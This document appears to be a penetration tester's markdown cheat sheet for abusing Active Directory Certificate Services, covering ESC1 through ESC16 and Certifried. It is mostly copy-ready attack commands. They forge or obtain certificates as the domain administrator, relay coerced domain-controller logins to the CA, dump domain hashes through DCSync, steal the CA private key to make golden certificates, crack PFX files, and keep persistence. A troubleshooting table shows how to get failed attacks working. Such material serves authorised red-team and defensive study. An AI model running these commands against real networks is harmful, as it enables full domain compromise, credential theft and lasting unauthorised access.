# ADCS (certificate services) — ESC1 to ESC16

> **What is going on.** A certificate from the domain's CA is a second kind of credential: show a certificate that says "I am X" and Kerberos gives you X's ticket and NT hash. So the question for every template is *can I obtain a certificate with someone else's name in it?* — because I may type the name myself (ESC1), edit the template (ESC4), control the CA (ESC7), relay a machine's login to the CA (ESC8), or rename myself for a moment (ESC9/10/16). Background: [00-concepts.md §4](00-concepts.md#4-certificates-adcs-as-a-second-kind-of-credential).

Variables: see [00-methodology.md](00-methodology.md). Tool: `certipy` (Kali: `certipy-ad`). Flags below are Certipy v4/v5;
run `certipy <verb> -h` once, a few flags were renamed between versions.

## 1. Find

```bash
nxc ldap $DC -u $U -p "$P" -M adcs                                   # is there a CA at all?
certipy find -u $U@$DOM -p "$P" -dc-ip $DC -vulnerable -stdout       # the one command that matters
certipy find -u $U@$DOM -p "$P" -dc-ip $DC -enabled -old-bloodhound  # full dump / BloodHound import
# Windows: .\Certify.exe find /vulnerable
```

Re-run `find` **as every new principal**: "vulnerable" is computed for the groups of the account you run it with.
Read three things per template: *Enrollment Rights* (who), *Enrollee Supplies Subject* / flags (what), *EKUs* (usable for logon?).
Logon-capable EKUs: Client Authentication, PKINIT Client Authentication, Smart Card Logon, Any Purpose, or no EKU.

## 2. Use a certificate

```bash
certipy auth -pfx administrator.pfx -dc-ip $DC                # → TGT (.ccache) + NT hash
certipy auth -pfx dc01.pfx -dc-ip $DC -username 'dc01$' -domain $DOM
export KRB5CCNAME=$PWD/administrator.ccache;  secretsdump.py -k -no-pass dc01.$DOM
```

| Error | Meaning / fix |
|---|---|
| `KDC_ERR_PADATA_TYPE_NOSUPP` | DC has no PKINIT cert → use Schannel: `certipy auth -pfx x.pfx -dc-ip $DC -ldap-shell` → `add_user_to_group`, `set_rbcd`, `change_password` |
| `KRB_AP_ERR_SKEW` | sync the clock (`ntpdate -u $DC`) |
| `KDC_ERR_CERTIFICATE_MISMATCH` / "object SID mismatch" | strong mapping enforced → add `-sid <target objectSid>` at request time (ESC1/ESC6) |
| `KDC_ERR_CLIENT_NOT_TRUSTED` | CA not in NTAuth, or cert revoked/expired |
| `CERTSRV_E_TEMPLATE_DENIED` | you (this principal) cannot enroll — check group membership / use the machine account |

## 3. ESC table

| ESC | Condition | Exploit |
|---|---|---|
| **1** | Template: enrollee supplies subject + logon EKU + you can enroll | `certipy req -u $U@$DOM -p "$P" -dc-ip $DC -target ca.$DOM -ca 'CA-NAME' -template T -upn administrator@$DOM [-sid S-1-5-21-…-500]` |
| **2** | Template has Any Purpose EKU or no EKU | use the cert as an enrollment agent → continue as ESC3 |
| **3** | Template with Certificate Request Agent EKU + a second template that allows on-behalf-of | `certipy req … -template AgentT` → `certipy req … -template User -on-behalf-of "CORP\\administrator" -pfx agent.pfx` |
| **4** | You have write rights on a template object | v4: `certipy template -u … -template T -save-old` · v5: `-write-default-configuration` → now it is ESC1 → restore with `-configuration T.json` / `-write-configuration` |
| **5** | Write on PKI AD objects (CA computer object, `NTAuthCertificates`, container ACLs) | compromise the CA host → golden certificate (§5) |
| **6** | CA flag `EDITF_ATTRIBUTESUBJECTALTNAME2` | any template with client auth: add `-upn administrator@$DOM`. Patched DCs (May 2022+) need it combined with ESC9/10/16 |
| **7** | You hold `ManageCA` or `ManageCertificates` on the CA | steps in §4 |
| **8** | Web enrollment over HTTP (`/certsrv`) without EPA | `certipy relay -target http://ca.$DOM -template DomainController` + coerce the DC → `dc01.pfx` → auth → DCSync |
| **9** | Template flag `NoSecurityExtension` + you have GenericWrite on some user A | UPN swap, §4 |
| **10** | Weak mapping registry on the DC (`StrongCertificateBindingEnforcement=0` or UPN mapping for Schannel) + GenericWrite on a user | same UPN swap as ESC9; Schannel variant → `-ldap-shell` |
| **11** | CA accepts unencrypted RPC requests (`IF_ENFORCEENCRYPTICERTREQUEST` off) | `certipy relay -target rpc://ca.$DOM -ca 'CA-NAME' -template DomainController` + coerce |
| **13** | Template issuance policy OID is linked to a group (`msDS-OIDToGroupLink`) | just enroll: the ticket you get from that cert carries the group |
| **14** | Weak explicit mapping (`altSecurityIdentities`) you can write or match | craft/obtain a cert that matches the mapping string of the target |
| **15** (EKUwu, CVE-2024-49019) | Schema **v1** template with enrollee-supplied subject (e.g. `WebServer`), unpatched CA (Nov 2024) | `certipy req … -template WebServer -upn administrator@$DOM -application-policies 'Client Authentication'` → `certipy auth -pfx … -ldap-shell` |
| **16** | CA globally disables the SID security extension | UPN swap as ESC9, on **any** client-auth template |
| Certifried (CVE-2022-26923) | unpatched (May 2022), MachineAccountQuota > 0 | add a computer, set its `dNSHostName` to the DC's, request `Machine` template → cert for `DC$` |

## 4. Multi-step ones

**ESC7 — ManageCA → issue a denied SubCA request**

```bash
C="certipy ca -u $U@$DOM -p $P -dc-ip $DC -target ca.$DOM -ca CA-NAME"
$C -add-officer $U                       # ManageCA lets you grant yourself ManageCertificates
$C -enable-template SubCA
certipy req -u $U@$DOM -p "$P" -dc-ip $DC -target ca.$DOM -ca 'CA-NAME' -template SubCA -upn administrator@$DOM
#   → denied; answer "y" to save the private key, note the request ID
$C -issue-request <ID>
certipy req -u $U@$DOM -p "$P" -dc-ip $DC -target ca.$DOM -ca 'CA-NAME' -retrieve <ID>
```

**ESC9 / ESC10 / ESC16 — UPN swap** (you = `$U` with GenericWrite over account `A`; goal = `administrator`)

```bash
certipy shadow auto -u $U@$DOM -p "$P" -account A -dc-ip $DC                 # get A's NT hash (or reset its password)
certipy account update -u $U@$DOM -p "$P" -user A -upn administrator -dc-ip $DC      # A's UPN := administrator (no @domain)
certipy req -u A@$DOM -hashes :<A hash> -dc-ip $DC -target ca.$DOM -ca 'CA-NAME' -template <T>
certipy account update -u $U@$DOM -p "$P" -user A -upn A@$DOM -dc-ip $DC             # put it back BEFORE auth
certipy auth -pfx administrator.pfx -domain $DOM -dc-ip $DC
```

**ESC8 / ESC11 — relay**

```bash
certipy relay -target http://ca.$DOM -template DomainController          # listener
PetitPotam.py -u $U -p "$P" -d $DOM <your IP> dc01.$DOM                   # coerce (see 02 §5)
certipy auth -pfx dc01.pfx -dc-ip $DC && secretsdump.py -hashes :<dc01$ hash> $DOM/'dc01$'@$DC -just-dc
```

The CA is on the DC itself? You cannot relay the DC to itself → coerce a *different* privileged machine, or use another ESC.

## 5. After domain admin: golden certificate

```bash
certipy ca -backup -u administrator@$DOM -hashes :$H -ca 'CA-NAME' -target ca.$DOM      # → CA-NAME.pfx (CA private key)
certipy forge -ca-pfx CA-NAME.pfx -upn administrator@$DOM -subject 'CN=Administrator,CN=Users,DC=corp,DC=local'
certipy auth -pfx administrator_forged.pfx -dc-ip $DC
```

## 6. Certificates as loot

- `.pfx` / `.p12` / `.pem` + key found on a share or in a user profile → try `certipy auth -pfx` directly; password-protected → `pfx2john x.pfx > h` → john.
- `certipy cert -pfx x.pfx -nokey -out x.crt` / `-nocert -out x.key` to split for `evil-winrm -c x.crt -k x.key -S` (WinRM over 5986 with client cert).
- Windows: `certutil -user -store My`, `.\Certify.exe request /ca:ca.corp.local\CA-NAME /template:T /altname:administrator`, then `Rubeus asktgt /certificate:`.
- A user's own valid cert survives a password reset → persistence.

Reference with full theory: [codex ESC1 skill](../02-reference/codex-skills/ad-cs-esc1-abuse/SKILL.md). Search terms: `certipy wiki ESCn`, `Certified Pre-Owned`.
